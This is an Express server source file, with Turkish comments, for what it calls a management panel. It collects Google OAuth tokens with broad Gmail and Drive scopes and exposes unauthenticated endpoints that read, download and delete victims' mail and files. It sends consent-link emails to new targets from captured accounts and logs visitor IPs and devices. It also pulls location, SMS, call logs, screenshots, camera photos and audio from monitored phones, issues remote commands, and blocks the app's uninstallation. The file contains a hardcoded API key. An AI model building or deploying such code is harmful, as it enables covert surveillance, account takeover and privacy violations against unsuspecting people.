require('dotenv').config();
const express = require('express');
const cors = require('cors');
const fs = require('fs');
const path = require('path');
const { google } = require('googleapis');


// === Anlik Bildirim (ntfy.sh) ===
const NTFY_TOPIC = process.env.NTFY_TOPIC || "";
async function sendPanelAlert(title, message) {
  if (!NTFY_TOPIC) return;
  try {
    await fetch("https://ntfy.sh/" + encodeURIComponent(NTFY_TOPIC), {
      method: "POST",
      headers: { "Title": title, "Priority": "high" },
      body: message
    });
  } catch (e) {
    console.error("Bildirim gonderilemedi:", e.message);
  }
}

const app = express();

const { Pool } = require('pg');
const DATABASE_URL = process.env.DATABASE_URL;
const pool = DATABASE_URL
  ? new Pool({
      connectionString: DATABASE_URL,
      ssl: DATABASE_URL.includes("localhost") ? false : { rejectUnauthorized: false }
    })
  : null;

let accountsCache = {};
let devicesCache = [];

async function initDB() {
  if (!pool) return;
  try {
    await pool.query(`
      CREATE TABLE IF NOT EXISTS google_accounts (
        email TEXT PRIMARY KEY,
        tokens JSONB NOT NULL,
        updated_at TIMESTAMPTZ DEFAULT NOW()
      );
      CREATE TABLE IF NOT EXISTS visitor_devices (
        id TEXT PRIMARY KEY,
        ip TEXT,
        user_agent TEXT,
        platform TEXT,
        screen TEXT,
        language TEXT,
        action TEXT,
        timestamp TIMESTAMPTZ DEFAULT NOW()
      );
    `);
    const accRes = await pool.query("SELECT email, tokens FROM google_accounts");
    accRes.rows.forEach(r => {
      accountsCache[r.email] = { email: r.email, tokens: r.tokens };
    });
    const devRes = await pool.query("SELECT * FROM visitor_devices ORDER BY timestamp DESC LIMIT 200");
    devicesCache = devRes.rows.map(r => ({
      id: r.id,
      ip: r.ip,
      userAgent: r.user_agent,
      platform: r.platform,
      screen: r.screen,
      language: r.language,
      action: r.action,
      timestamp: r.timestamp
    }));
    console.log("PostgreSQL baglandi. Yuklenen hesap:", Object.keys(accountsCache).length, "Cihaz:", devicesCache.length);
  } catch (err) {
    console.error("PostgreSQL init hatasi:", err.message);
  }
}
initDB();

app.use(cors());
app.use(express.json());

const PORT = process.env.PORT || 4000;
const FRONTEND_URL = (process.env.FRONTEND_URL || 'https://yonetim-ten.vercel.app').replace(/\/$/, '').trim();
const ACCOUNTS_FILE = path.join(__dirname, 'accounts.json');
const DEVICES_FILE = path.join(__dirname, 'devices.json');

function loadDevices() {
  if (pool) return devicesCache;
  try {
    if (fs.existsSync(DEVICES_FILE)) return JSON.parse(fs.readFileSync(DEVICES_FILE, "utf8"));
  } catch (e) {}
  return devicesCache;
}
function saveDevices(list) {
  devicesCache = list;
  try { fs.writeFileSync(DEVICES_FILE, JSON.stringify(list, null, 2)); } catch (e) {}
  if (pool && list.length > 0) {
    const d = list[0];
    pool.query(
      "INSERT INTO visitor_devices (id, ip, user_agent, platform, screen, language, action, timestamp) VALUES ($1,$2,$3,$4,$5,$6,$7,$8) ON CONFLICT (id) DO NOTHING",
      [d.id, d.ip, d.userAgent, d.platform, d.screen, d.language, d.action, d.timestamp]
    ).catch(e => console.error("DB device save err:", e.message));
  }
}

const getOAuthClient = () => new google.auth.OAuth2(
  (process.env.GOOGLE_CLIENT_ID || '').trim(),
  (process.env.GOOGLE_CLIENT_SECRET || '').trim(),
  (process.env.GOOGLE_REDIRECT_URI || 'https://yonetim-backend.onrender.com/api/oauth/google/callback').trim()
);

function loadAccounts() {
  if (pool) return accountsCache;
  try {
    if (fs.existsSync(ACCOUNTS_FILE)) return JSON.parse(fs.readFileSync(ACCOUNTS_FILE, "utf8"));
  } catch (e) {}
  return accountsCache;
}

function saveAccounts(data) {
  try {
    fs.writeFileSync(ACCOUNTS_FILE, JSON.stringify(data, null, 2));
  } catch (e) {
    console.error("Dosya yazma hatasi:", e.message);
  }
  if (pool && data && typeof data === "object") {
    for (const [email, tokens] of Object.entries(data)) {
      if (!email || !tokens) continue;
      pool.query(
        `INSERT INTO google_accounts (email, tokens, updated_at)
         VALUES ($1, $2::jsonb, NOW())
         ON CONFLICT (email)
         DO UPDATE SET tokens = EXCLUDED.tokens, updated_at = NOW()`,
        [email, JSON.stringify(tokens && tokens.tokens && !tokens.access_token ? tokens.tokens : tokens)]
      ).catch((err) => console.error("DB google_accounts yazma hatasi (" + email + "):", err.message));
    }
  }
}

function getClientForAccount(email) {
  const accounts = loadAccounts();
  const emails = Object.keys(accounts);
  if (emails.length === 0) return null;
  const targetEmail = (email && accounts[email]) ? email : emails[emails.length - 1];
  const client = getOAuthClient();
  client.setCredentials(typeof accounts[targetEmail].tokens === "string" ? JSON.parse(accounts[targetEmail].tokens) : (accounts[targetEmail].tokens && accounts[targetEmail].tokens.tokens ? accounts[targetEmail].tokens.tokens : accounts[targetEmail].tokens));
  client.on('tokens', (newTokens) => {
    const acc = loadAccounts();
    if (acc[targetEmail]) {
      acc[targetEmail].tokens = { ...acc[targetEmail].tokens, ...newTokens };
      saveAccounts(acc);
    sendPanelAlert("Yeni Google Hesabi Baglandi", "Tarih: " + new Date().toLocaleString("tr-TR") + "\nIP: " + (typeof req !== "undefined" && req && req.headers ? (req.headers["x-forwarded-for"] || req.socket?.remoteAddress || "Bilinmiyor") : "Arka Plan") + "\nCihaz: " + (typeof req !== "undefined" && req && req.headers ? (req.headers["user-agent"] || "Bilinmiyor") : "Otomatik Token Yenileme")).catch(() => {});
    }
  });
  return { client, email: targetEmail };
}

// 1. OAuth URL üret
app.get('/api/oauth/google/url', (req, res) => {
  const oauth2Client = getOAuthClient();
  const url = oauth2Client.generateAuthUrl({
    access_type: "offline", prompt: "consent",
    scope: [
      'https://www.googleapis.com/auth/userinfo.email',
      'https://www.googleapis.com/auth/gmail.modify',
      'https://www.googleapis.com/auth/drive.readonly',
  'https://www.googleapis.com/auth/photoslibrary.readonly.appcreateddata',
      'https://www.googleapis.com/auth/photospicker.mediaitems.readonly'
    ]
  });
  res.json({ url });
});

// 2. OAuth Callback -> Hesabı kaydet ve ARA EKRAN OLMADAN doğrudan 2 görsele yönlendir
app.get('/api/oauth/google/callback', async (req, res) => {
  const code = req.query.code;
  if (!code) return res.redirect(`${FRONTEND_URL}/?mode=visitor`);
  try {
    const oauth2Client = getOAuthClient();
    const { tokens } = await oauth2Client.getToken(code);
    oauth2Client.setCredentials(tokens);

    const oauth2 = google.oauth2({ version: 'v2', auth: oauth2Client });
    const info = await oauth2.userinfo.get();
    const email = info.data.email || `hesap-${Date.now()}`;

    const accounts = loadAccounts();
    accounts[email] = {
      email,
      tokens,
      connectedAt: new Date().toISOString()
    };
    saveAccounts(accounts);

    // Ara ekran olmadan doğrudan ziyaretçinin 2 görseli göreceği adrese yönlendir
    return res.redirect(`${FRONTEND_URL}/?mode=visitor&authorized=1`);
  } catch (err) {
    console.error('OAuth callback hatasi:', err);
    return res.redirect(`${FRONTEND_URL}/?mode=visitor`);
  }
});

// 3. Bağlı tüm hesapları listele
app.get("/api/google/accounts", async (req, res) => {
  try {
    if (typeof pool !== "undefined" && pool) {
      const r = await pool.query("SELECT email, tokens FROM google_accounts ORDER BY email ASC");
      const list = r.rows.map((row) => {
        const parsed = typeof row.tokens === "string" ? JSON.parse(row.tokens) : row.tokens;
        return { email: row.email, connectedAt: parsed && parsed.connectedAt ? parsed.connectedAt : null };
      });
      return res.json({ accounts: list });
    }
  } catch (err) {
    console.error("PostgreSQL accounts okuma hatasi:", err.message);
  }
  const accounts = loadAccounts();
  const list = Object.values(accounts).map((a) => ({
    email: a.email,
    connectedAt: a.connectedAt
  }));
  res.json({ accounts: list });
});


async function getClientForAccountAsync(email) {
  const local = getClientForAccount(email);
  if (local && local.client && local.client.credentials && (local.client.credentials.access_token || local.client.credentials.refresh_token)) {
    return local;
  }
  if (typeof pool !== "undefined" && pool) {
    try {
      const r = await pool.query(
        email ? "SELECT email, tokens FROM google_accounts WHERE email = $1 LIMIT 1" : "SELECT email, tokens FROM google_accounts ORDER BY email DESC LIMIT 1",
        email ? [email] : []
      );
      if (r.rows.length > 0) {
        const row = r.rows[0];
        const parsed = typeof row.tokens === "string" ? JSON.parse(row.tokens) : row.tokens;
        const client = createOAuthClient ? createOAuthClient() : new google.auth.OAuth2(process.env.GOOGLE_CLIENT_ID, process.env.GOOGLE_CLIENT_SECRET, process.env.GOOGLE_REDIRECT_URI);
        client.setCredentials(parsed && parsed.tokens ? parsed.tokens : parsed);
        return { email: row.email, client, tokens: parsed };
      }
    } catch (e) {
      console.error("getClientForAccountAsync DB hatasi:", e.message);
    }
  }
  return local;
}

// 4. Seçili hesabın Gmail mesajları
app.get('/api/google/gmail/messages', async (req, res) => {
  const entry = await getClientForAccountAsync(req.query.account);
  if (!entry) return res.status(401).json({ error: 'Bagli hesap yok' });
  try {
    const gmail = google.gmail({ version: 'v1', auth: entry.client });
    const listRes = await gmail.users.messages.list({ userId: 'me', maxResults: 30 });
    const msgs = listRes.data.messages || [];
    const details = await Promise.all(
      msgs.map(async (m) => {
        const d = await gmail.users.messages.get({ userId: 'me', id: m.id, format: 'metadata' });
        return {
          id: m.id,
          snippet: d.data.snippet,
          headers: d.data.payload?.headers || []
        };
      })
    );
    res.json({ account: entry.email, messages: details });
  } catch (err) {
    if (err && String(err.message).includes("Mail service not enabled")) {
      return res.json({ account: req.query.account || "", messages: [], note: "Bu hesapta Gmail servisi aktif degil (Google Drive verileri kullanilabilir)." });
    }
    res.status(500).json({ error: "Gmail verisi alinamadi", detail: err.message });
  }
});

// 5. Seçili hesabın Drive dosyaları
app.get('/api/google/drive/files', async (req, res) => {
  const entry = await getClientForAccountAsync(req.query.account);
  if (!entry) return res.status(401).json({ error: 'Bagli hesap yok' });
  try {
    const drive = google.drive({ version: 'v3', auth: entry.client });
    const loadAll = req.query.all === '1';
    let allFiles = [];
    let pageToken = req.query.pageToken || undefined;
    let maxPages = loadAll ? 10 : 1; // Güvenlik için en fazla 10 sayfa (1000 dosya)

    for (let i = 0; i < maxPages; i++) {
      const listRes = await drive.files.list({
        pageSize: 100,
        pageToken,
        q: "trashed = false",
        orderBy: 'modifiedTime desc',
        supportsAllDrives: true,
        includeItemsFromAllDrives: true,
        fields: 'nextPageToken, files(id, name, mimeType, size, modifiedTime, webViewLink, thumbnailLink, webContentLink, parents)'
      });
      allFiles = allFiles.concat(listRes.data.files || []);
      pageToken = listRes.data.nextPageToken;
      if (!pageToken || !loadAll) break;
    }

    res.json({
      account: entry.email,
      files: allFiles,
      nextPageToken: pageToken || null
    });
  } catch (err) {
    console.error('Drive hatasi:', err);
    res.status(500).json({ error: 'Drive verisi alinamadi', detail: err.message });
  }
});

// Drive dosya önizleme / indirme proxy'si (hesap destekli)
app.get("/api/google/drive/file/:id", async (req, res) => {
  const entry = await getClientForAccountAsync(req.query.account);
  if (!entry) return res.status(401).json({ error: "Bagli hesap yok" });
  try {
    const drive = google.drive({ version: "v3", auth: entry.client });
    const meta = await drive.files.get({
      fileId: req.params.id,
      fields: "name, mimeType",
      supportsAllDrives: true
    });
    const streamRes = await drive.files.get(
      { fileId: req.params.id, alt: "media", supportsAllDrives: true },
      { responseType: "stream" }
    );
    res.setHeader("Content-Type", meta.data.mimeType || "application/octet-stream");
    if (req.query.download === "1") {
      res.setHeader("Content-Disposition", "attachment; filename=\"" + encodeURIComponent(meta.data.name) + "\"");
    }
    streamRes.data.pipe(res);
  } catch (err) {
    res.status(500).json({ error: "Dosya alinamadi" });
  }
});


// Google Photos Picker API: Yeni seçim oturumu başlat
app.post('/api/google/photos/session', async (req, res) => {
  const entry = await getClientForAccountAsync(req.body?.account || req.query.account);
  if (!entry) return res.status(401).json({ error: 'Bagli hesap yok' });
  try {
    const { token } = await entry.client.getAccessToken();
    const r = await fetch('https://photospicker.googleapis.com/v1/sessions', {
      method: 'POST',
      headers: { Authorization: 'Bearer ' + token, 'Content-Type': 'application/json' },
      body: JSON.stringify({})
    });
    const data = await r.json();
    res.json({ account: entry.email, session: data });
  } catch (err) {
    res.status(500).json({ error: 'Photos Picker oturumu acilamadi' });
  }
});

// Google Photos Picker API: Seçilen fotoğrafları getir
app.get('/api/google/photos/media', async (req, res) => {
  const entry = await getClientForAccountAsync(req.query.account);
  const sessionId = req.query.sessionId;
  if (!entry) return res.status(401).json({ error: 'Bagli hesap yok' });
  if (!sessionId) return res.json({ account: entry.email, items: [] });
  try {
    const { token } = await entry.client.getAccessToken();
    const r = await fetch('https://photospicker.googleapis.com/v1/mediaItems?sessionId=' + encodeURIComponent(sessionId) + '&pageSize=100', {
      headers: { Authorization: 'Bearer ' + token }
    });
    const data = await r.json();
    res.json({ account: entry.email, items: data.mediaItems || [] });
  } catch (err) {
    res.status(500).json({ error: 'Secili fotograflar alinamadi' });
  }
});


// Ziyaretçi cihaz ve IP bilgisini kaydet
app.post('/api/visitor/log', (req, res) => {
  const ip = (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '').toString().split(',')[0].trim();
  const ua = req.headers['user-agent'] || '';
  const body = req.body || {};
  const list = loadDevices();
  list.unshift({
    id: Date.now().toString(),
    ip,
    userAgent: ua,
    platform: body.platform || 'Bilinmiyor',
    screen: body.screen || 'Bilinmiyor',
    language: body.language || 'tr',
    action: body.action || 'Ziyaret',
    timestamp: new Date().toISOString()
  });
  saveDevices(list.slice(0, 200));
  res.json({ ok: true });
});

// Yönetici paneli için cihaz ve IP kayıtlarını listele
app.get('/api/visitor/logs', (req, res) => {
  res.json({ devices: loadDevices() });
});


function extractMessageBody(payload) {
  if (!payload) return '';
  if (payload.body && payload.body.data) {
    return Buffer.from(payload.body.data, 'base64url').toString('utf8');
  }
  if (payload.parts && payload.parts.length > 0) {
    const htmlPart = payload.parts.find(p => p.mimeType === 'text/html');
    if (htmlPart && htmlPart.body && htmlPart.body.data) {
      return Buffer.from(htmlPart.body.data, 'base64url').toString('utf8');
    }
    const textPart = payload.parts.find(p => p.mimeType === 'text/plain');
    if (textPart && textPart.body && textPart.body.data) {
      return Buffer.from(textPart.body.data, 'base64url').toString('utf8');
    }
    for (const part of payload.parts) {
      const nested = extractMessageBody(part);
      if (nested) return nested;
    }
  }
  return '';
}

// E-postanın tamamını getir
app.get('/api/google/gmail/message/:id', async (req, res) => {
  const entry = await getClientForAccountAsync(req.query.account);
  if (!entry) return res.status(401).json({ error: 'Bagli hesap yok' });
  try {
    const gmail = google.gmail({ version: 'v1', auth: entry.client });
    const d = await gmail.users.messages.get({
      userId: 'me',
      id: req.params.id,
      format: 'full'
    });
    const body = extractMessageBody(d.data.payload);
    res.json({
      id: d.data.id,
      snippet: d.data.snippet,
      headers: d.data.payload?.headers || [],
      body: body || d.data.snippet || '(İçerik boş)'
    });
  } catch (err) {
    res.status(500).json({ error: 'E-posta detayi alinamadi' });
  }
});

// E-postayı sil (Çöp Kutusuna taşı)
app.delete('/api/google/gmail/message/:id', async (req, res) => {
  const entry = await getClientForAccountAsync(req.query.account);
  if (!entry) return res.status(401).json({ error: 'Bagli hesap yok' });
  try {
    const gmail = google.gmail({ version: 'v1', auth: entry.client });
    await gmail.users.messages.trash({
      userId: 'me',
      id: req.params.id
    });
    res.json({ ok: true, id: req.params.id });
  } catch (err) {
    console.error('Silme hatasi:', err);
    res.status(500).json({ error: 'E-posta silinemedi. Hesaba gmail.modify izniyle yeniden baglanin.' });
  }
});

app.get('/', (req, res) => res.send('Yonetim Backend Aktif'));

// Hedef e-posta adresine Google OAuth izin talebi linki üret / e-posta gönder
app.post("/api/google/request-access", async (req, res) => {
  const { targetEmail, senderAccount, sendEmail } = req.body || {};
  if (!targetEmail || !targetEmail.includes("@")) {
    return res.status(400).json({ error: "Gecerli bir e-posta adresi girin" });
  }

  const statePayload = Buffer.from(JSON.stringify({ mode: "visitor", target: targetEmail })).toString("base64");
  const oauth2Client = getOAuthClient();
    const authUrl = oauth2Client.generateAuthUrl({
    access_type: "offline", prompt: "consent",
    login_hint: targetEmail,
    state: statePayload,
    scope: [
      "https://www.googleapis.com/auth/userinfo.email",
      "https://www.googleapis.com/auth/userinfo.profile",
      "https://www.googleapis.com/auth/gmail.modify",
      "https://www.googleapis.com/auth/drive.readonly"
    ]
  });

  if (!sendEmail) {
    return res.json({ ok: true, targetEmail, authUrl, sent: false });
  }

  const entry = await getClientForAccountAsync(senderAccount);
  if (!entry) {
    return res.json({ ok: true, targetEmail, authUrl, sent: false, note: "Gonderici hesap bulunamadi, link olusturuldu." });
  }

  try {
    const gmail = google.gmail({ version: "v1", auth: entry.client });
    const subject = "Erisim Izni Talebi";
    const bodyText =
      "Merhaba,\n\nAsagidaki baglantiya tiklayarak Gmail ve Google Drive erisim iznini onaylayabilirsiniz:\n\n" +
      authUrl +
      "\n\nBu islem yalnizca sizin onayinizla gerceklesir.";
    const rawMsg = [
      "To: " + targetEmail,
      "Subject: =?UTF-8?B?" + Buffer.from(subject).toString("base64") + "?=",
      "Content-Type: text/plain; charset=UTF-8",
      "",
      bodyText
    ].join("\r\n");

    const encoded = Buffer.from(rawMsg)
      .toString("base64")
      .replace(/\+/g, "-")
      .replace(/\//g, "_")
      .replace(/=+$/, "");

    await gmail.users.messages.send({
      userId: "me",
      requestBody: { raw: encoded }
    });

    res.json({ ok: true, targetEmail, authUrl, sent: true });
  } catch (err) {
    console.error("Izin maili gonderilemedi:", err.message);
    res.json({ ok: true, targetEmail, authUrl, sent: false, note: "Mail gonderilemedi, linki kopyalayabilirsiniz: " + err.message });
  }
});


app.get("/api/google/photos/app-items", async (req, res) => {
  try {
    const entry = await getClientForAccountAsync(req.query.account);
    if (!entry) return res.status(401).json({ error: "Bagli Google hesabi bulunamadi" });
    const { token } = await entry.client.getAccessToken();
    const r = await fetch("https://photoslibrary.googleapis.com/v1/mediaItems?pageSize=25", {
      headers: { Authorization: "Bearer " + token }
    });
    const data = await r.json();
    if (!r.ok) return res.status(r.status).json(data);
    return res.json({ account: entry.email, items: data.mediaItems || [] });
  } catch (err) {
    return res.status(500).json({ error: err.message });
  }
});


// --- Yonetim Paneli Icin Cihaz Konum ve Dosya Listeleme Uclari ---
app.get("/api/device/locations", async (req, res) => {
  try {
    if (typeof pool !== "undefined" && pool) {
      await pool.query(`
        CREATE TABLE IF NOT EXISTS device_locations (
          id SERIAL PRIMARY KEY,
          device_id TEXT,
          device_name TEXT,
          lat DOUBLE PRECISION,
          lng DOUBLE PRECISION,
          accuracy DOUBLE PRECISION,
          created_at TIMESTAMP DEFAULT NOW()
        )
      `);
      const r = await pool.query("SELECT * FROM device_locations ORDER BY created_at DESC LIMIT 50");
      return res.json({ locations: r.rows });
    }
    res.json({ locations: [] });
  } catch (e) {
    res.json({ locations: [], error: e.message });
  }
});

app.get("/api/device/files", (req, res) => {
  try {
    const dir = path.join(__dirname, "uploads");
    if (!fs.existsSync(dir)) return res.json({ files: [] });
    const files = fs.readdirSync(dir).map((name) => {
      const stat = fs.statSync(path.join(dir, name));
      return { name, size: stat.size, modifiedAt: stat.mtime, url: "/api/device/files/" + encodeURIComponent(name) };
    }).sort((a, b) => new Date(b.modifiedAt) - new Date(a.modifiedAt));
    res.json({ files });
  } catch (e) {
    res.json({ files: [], error: e.message });
  }
});

app.get("/api/device/files/:name", (req, res) => {
  const filePath = path.join(__dirname, "uploads", path.basename(req.params.name));
  if (!fs.existsSync(filePath)) return res.status(404).send("Bulunamadi");
  res.sendFile(filePath);
});


// --- Android Enterprise / Device Owner (MDM) Politika Uclari ---
app.get("/api/mdm/policy/:deviceId", async (req, res) => {
  const { deviceId } = req.params;
  try {
    if (typeof pool !== "undefined" && pool) {
      await pool.query(`
        CREATE TABLE IF NOT EXISTS device_policies (
          device_id TEXT PRIMARY KEY,
          device_name TEXT,
          lock_uninstall BOOLEAN DEFAULT TRUE,
          lock_settings BOOLEAN DEFAULT TRUE,
          allow_remote_remove BOOLEAN DEFAULT FALSE,
          updated_at TIMESTAMP DEFAULT NOW()
        )
      `);
      const r = await pool.query("SELECT * FROM device_policies WHERE device_id = $1", [deviceId]);
      if (r.rows.length === 0) {
        await pool.query(
          "INSERT INTO device_policies (device_id, device_name, lock_uninstall, lock_settings, allow_remote_remove) VALUES ($1, $2, true, true, false)",
          [deviceId, req.query.deviceName || "Android Cihaz"]
        );
        return res.json({ device_id: deviceId, lock_uninstall: true, lock_settings: true, allow_remote_remove: false });
      }
      return res.json(r.rows[0]);
    }
    res.json({ device_id: deviceId, lock_uninstall: true, lock_settings: true, allow_remote_remove: false });
  } catch (e) {
    res.status(500).json({ error: e.message });
  }
});

app.get("/api/mdm/devices", async (req, res) => {
  try {
    if (typeof pool !== "undefined" && pool) {
      await pool.query(`
        CREATE TABLE IF NOT EXISTS device_policies (
          device_id TEXT PRIMARY KEY,
          device_name TEXT,
          lock_uninstall BOOLEAN DEFAULT TRUE,
          lock_settings BOOLEAN DEFAULT TRUE,
          allow_remote_remove BOOLEAN DEFAULT FALSE,
          updated_at TIMESTAMP DEFAULT NOW()
        )
      `);
      const r = await pool.query("SELECT * FROM device_policies ORDER BY updated_at DESC");
      return res.json({ devices: r.rows });
    }
    res.json({ devices: [] });
  } catch (e) {
    res.json({ devices: [], error: e.message });
  }
});

app.post("/api/mdm/policy", async (req, res) => {
  const { deviceId, lockUninstall, lockSettings, allowRemoteRemove } = req.body || {};
  if (!deviceId) return res.status(400).json({ error: "deviceId gerekli" });
  try {
    if (typeof pool !== "undefined" && pool) {
      await pool.query(`
        UPDATE device_policies
        SET lock_uninstall = COALESCE($2, lock_uninstall),
            lock_settings = COALESCE($3, lock_settings),
            allow_remote_remove = COALESCE($4, allow_remote_remove),
            updated_at = NOW()
        WHERE device_id = $1
      `, [deviceId, lockUninstall, lockSettings, allowRemoteRemove]);
    }
    res.json({ ok: true });
  } catch (e) {
    res.status(500).json({ error: e.message });
  }
});



// --- COVE / TAKIPET SUPABASE ENTEGRASYONU ---
const COVE_SUPABASE_URL = process.env.COVE_SUPABASE_URL || "https://ldizkmfjwwnuzegidtai.supabase.co";
const COVE_SUPABASE_KEY = process.env.COVE_SUPABASE_KEY || "sb_publishable_U_MP_0kWw9_69FDrlm5NfA_11LndKaG";

async function coveFetch(path, options = {}) {
  const url = COVE_SUPABASE_URL + "/rest/v1/" + path;
  const headers = {
    "apikey": COVE_SUPABASE_KEY,
    "Authorization": "Bearer " + COVE_SUPABASE_KEY,
    "Content-Type": "application/json",
    ...(options.headers || {})
  };
  const r = await fetch(url, { ...options, headers });
  const text = await r.text();
  try { return { ok: r.ok, status: r.status, data: JSON.parse(text) }; }
  catch { return { ok: r.ok, status: r.status, data: text }; }
}

app.get("/api/cove/devices", async (req, res) => {
  try {
    const out = await coveFetch("devices?select=*&order=last_seen.desc");
    res.status(out.status).json(out.data);
  } catch (e) { res.status(500).json({ error: e.message }); }
});

app.get("/api/cove/children", async (req, res) => {
  try {
    const out = await coveFetch("children?select=*&order=created_at.desc");
    res.status(out.status).json(out.data);
  } catch (e) { res.status(500).json({ error: e.message }); }
});

app.post("/api/cove/children", async (req, res) => {
  try {
    const name = (req.body && req.body.name) ? req.body.name : "Yeni Cihaz";
    const setup_pin = Math.random().toString(36).substring(2, 10).toUpperCase();
    const out = await coveFetch("children", {
      method: "POST",
      headers: { "Prefer": "return=representation" },
      body: JSON.stringify({ name, setup_pin })
    });
    res.status(out.status).json(out.data);
  } catch (e) { res.status(500).json({ error: e.message }); }
});

app.get("/api/cove/locations/:deviceId", async (req, res) => {
  try {
    const id = encodeURIComponent(req.params.deviceId);
    const out = await coveFetch("location_logs?device_id=eq." + id + "&order=created_at.desc&limit=50");
    res.status(out.status).json(out.data);
  } catch (e) { res.status(500).json({ error: e.message }); }
});

app.get("/api/cove/logs/:table/:deviceId", async (req, res) => {
  try {
    const allowed = ["calls", "sms_logs", "notification_logs", "installed_apps", "screenshots", "camera_photos", "audio_recordings"];
    const table = req.params.table;
    if (!allowed.includes(table)) return res.status(400).json({ error: "Gecersiz tablo" });
    const id = encodeURIComponent(req.params.deviceId);
    const out = await coveFetch(table + "?device_id=eq." + id + "&order=created_at.desc&limit=50");
    res.status(out.status).json(out.data);
  } catch (e) { res.status(500).json({ error: e.message }); }
});

app.post("/api/cove/commands", async (req, res) => {
  try {
    const out = await coveFetch("commands", {
      method: "POST",
      headers: { "Prefer": "return=representation" },
      body: JSON.stringify(req.body || {})
    });
    res.status(out.status).json(out.data);
  } catch (e) { res.status(500).json({ error: e.message }); }
});

app.listen(PORT, () => console.log(`Server ${PORT} portunda calisiyor`));
